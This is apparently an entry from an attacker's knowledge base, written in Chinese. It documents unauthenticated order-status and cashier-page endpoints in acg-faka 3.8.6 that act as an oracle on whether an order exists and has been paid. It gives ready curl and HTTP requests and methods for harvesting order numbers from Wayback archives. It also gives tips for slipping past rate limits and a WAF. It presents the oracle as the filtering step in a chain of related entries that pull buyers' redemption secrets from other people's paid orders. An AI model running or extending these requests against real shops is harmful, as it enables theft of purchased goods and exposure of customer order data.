# acg-faka 3.8.6：/user/api/order/state + /user/pay/order.{tradeNo}.{payId} 免鉴权订单存在性/状态 oracle

## 0. 指纹与定位
- Cookie 名 `ACG-SHOP`；路由 `/user/api/<Controller>/<action>`（驼峰）；前台主题 `hc-*`，`Pay.trade(...)` JS。
- 本次目标版本：acg-faka **3.8.6**（定制版，收银页模板与官方略有差异）。
- 两个入口都在前台用户域，均未加登录墙：
  - `POST /user/api/order/state`（AJAX 轮询用，官方前台支付页会定时调）
  - `GET /user/pay/order.{tradeNo}.{payId}`（收银台页面，服务端直出）
- `www.` 通道被边缘掐 TLS 时改用 apex 同名 vhost（`https://<apex>/...`），同一后端，行为一致。

## 1. 前置条件
- 无需账号 / Cookie / Token / 验证码。
- 需要一个格式合法的 **18 位纯数字订单号**。来源：
  1. Wayback CDX 里 Epay 回跳 URL 的 `out_trade_no` / `tradeNo` / `trade_no`（优先带 `trade_status=TRADE_SUCCESS` 的）；流程见 kb id=1128。
  2. 旧版 acg-faka 订单号构成 `mt_rand(100,999) + date('ymdHis') + mt_rand(100,999)`：时间窗口已知时每秒只有 ~81 万组合，但受限流约束，仅用于「某个已知下单时间点」的窄窗对账，不做穷举。
  3. 订单确认页 / 客服工单 / 晒单截图 / 支付平台商家后台。

## 2. 请求 A：订单状态 oracle（无鉴权）

```http
POST /user/api/order/state HTTP/1.1
Host: <TARGET>
Content-Type: application/x-www-form-urlencoded
X-Requested-With: XMLHttpRequest

tradeNo=<18位订单号>
```

```bash
curl -s 'https://<TARGET>/user/api/order/state' \
  -H 'X-Requested-With: XMLHttpRequest' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'tradeNo=<18位订单号>'
```

命中（他人已支付订单，零 Cookie）：

```json
{"code":200,"msg":"success","data":{"id":6402,"trade_no":"140260118100009622","amount":3,"status":1}}
```

未支付：

```json
{"code":200,"msg":"success","data":{"id":52115,"trade_no":"625196988450023685","amount":8.8,"status":0}}
```

阴性对照（不存在的单号）：

```json
{"code":0,"msg":"未查询到相关信息"}
```

要点：
- 返回字段只有 `id` / `trade_no` / `amount` / `status`，**不含** `secret`、`contact`、`user_id`、商品名。
- 同一 action 兼查**充值订单**（同表不同来源），因此充值单号在这里也能命中，不要因为「查单页查不到」就判接口失效。
- `status`：0 = 未支付，1 = 已支付。这就是「筛已付单」的最省请求入口 —— 比 `/user/api/index/query` 少返回字段、但更轻、限流更宽。

## 3. 请求 B：收银页（服务端直出，无鉴权）

```http
GET /user/pay/order.583260408233104748.4 HTTP/1.1
Host: <TARGET>
```

命中回显（HTTP 200，7728 字节，零 Cookie）：

```html
<body data-state="paid" ...>
  订单号 583260408233104748
  金额 15.00
  支付宝
  2026-04-08 23:31:04
  <img data-qr="https://pay.<支付域>/...">
</body>
```

不存在单号（HTTP 200，15 字节）：

```
订单不存在
```

已支付但该单所用**支付渠道模板已被删除**：

```json
{"code":0,"msg":"视图不存在"}
```

要点：
- `{payId}` 是支付渠道 id，小整数，逐个试 1..10 即可覆盖主流渠道；换 payId 只换渲染模板，订单号对应的订单数据不变。
- 页面给出 `data-state="pending|paid"`、金额、支付方式、创建时间、收款二维码链接 —— 足够做「这单是不是真的付过 / 用的哪个通道」的判定。
- **不含** `secret` / 兑换凭证 / 买家 `contact` / 到期信息（本目标用已知 secret 前缀 grep 0 命中）。所以本条是 oracle，取货另走 `/user/api/index/secret`、`/user/api/index/query`。

## 4. 判据速查

| 输入 / 响应 | 含义 |
|---|---|
| `order/state` → `code:200` + `data.trade_no` 回显该单号 | 接口成立，无归属校验 |
| `data.status == 1` | 已支付，值得转入取货面 |
| `data.status == 0` | 未支付 |
| `{"code":0,"msg":"未查询到相关信息"}` | 单号不存在（oracle 的阴性一侧） |
| `pay/order.<单号>.<payId>` → 200 + `data-state="paid"` | 收银页命中，已支付 |
| 200 + 15 字节 `订单不存在` | 单号不存在 |
| `{"code":0,"msg":"视图不存在"}` | 单号存在、但该支付渠道模板已删（说明渠道下线） |

## 5. 为什么值得记
- 零成本、零凭据、零噪音：一个 POST 就能把任意候选单号分成「不存在 / 未付 / 已付」三类，且带回金额 —— 是批量筛 Wayback/CDX 单号池的**前置过滤器**，避免把限流更严的 `/query`、`/secret` 浪费在死号上。
- 两个入口可交叉验证：`order/state` 说已付、收银页 `data-state=paid` 在同一单上一致，即可确认状态判定没有踩到缓存/模板问题。
- 收银页还能判「某支付渠道是否下线」（`视图不存在`），对同族站点做支付面测绘有用。

## 6. 失败常见原因
1. **单号位数不对**：必须 18 位纯数字；14/16 位会走不通或回空。充值单号也吃 18 位。
2. **单号已删除或从未存在** → `未查询到相关信息` / `订单不存在`，别当成接口关闭。
3. 收银页返回 `视图不存在` → 不是单号问题，是 payId 对应的渠道模板被删；换 payId。
4. 连发几次后 TLS 直接断（软 WAF）→ 降速串行（≥1.5–2s/请求），并换 apex/www 通道。
5. 直连 `--noproxy '*'` 回 000（CF/边缘限制）→ 改走平台记录代理；判定只看 JSON 的 `code` 与页面字节数，代理自身的 HTML 也会 200。
6. 参数名写死：本接口是 `tradeNo`（大写 N），与 `/user/api/index/secret` 的 `tradeNo` 一致；`/user/api/index/query` 用的是 `keywords`（18 位）或联系方式。

## 7. 与既有条目的关系（查重结论）
- kb id=**1128**：`/user/api/index/secret` 免鉴权取货 + Wayback Epay 单号收割（上游：单号从哪来）。
- kb id=**1133**：`/user/api/index/query` 免鉴权按 18 位单号读整单并回吐 `secret`（取货主力）。
- kb id=**1139**：`/user/api/index/stock`、`valuation` 不校验商品 status（下架商品库存/价格泄露）。
- 本条补的是**筛单层**：`order/state` ⊕ `pay/order.*` 的存在性/支付状态/渠道 oracle，字段少但更轻、更抗限流，负责在 1128→1133 之间做过滤与交叉验证。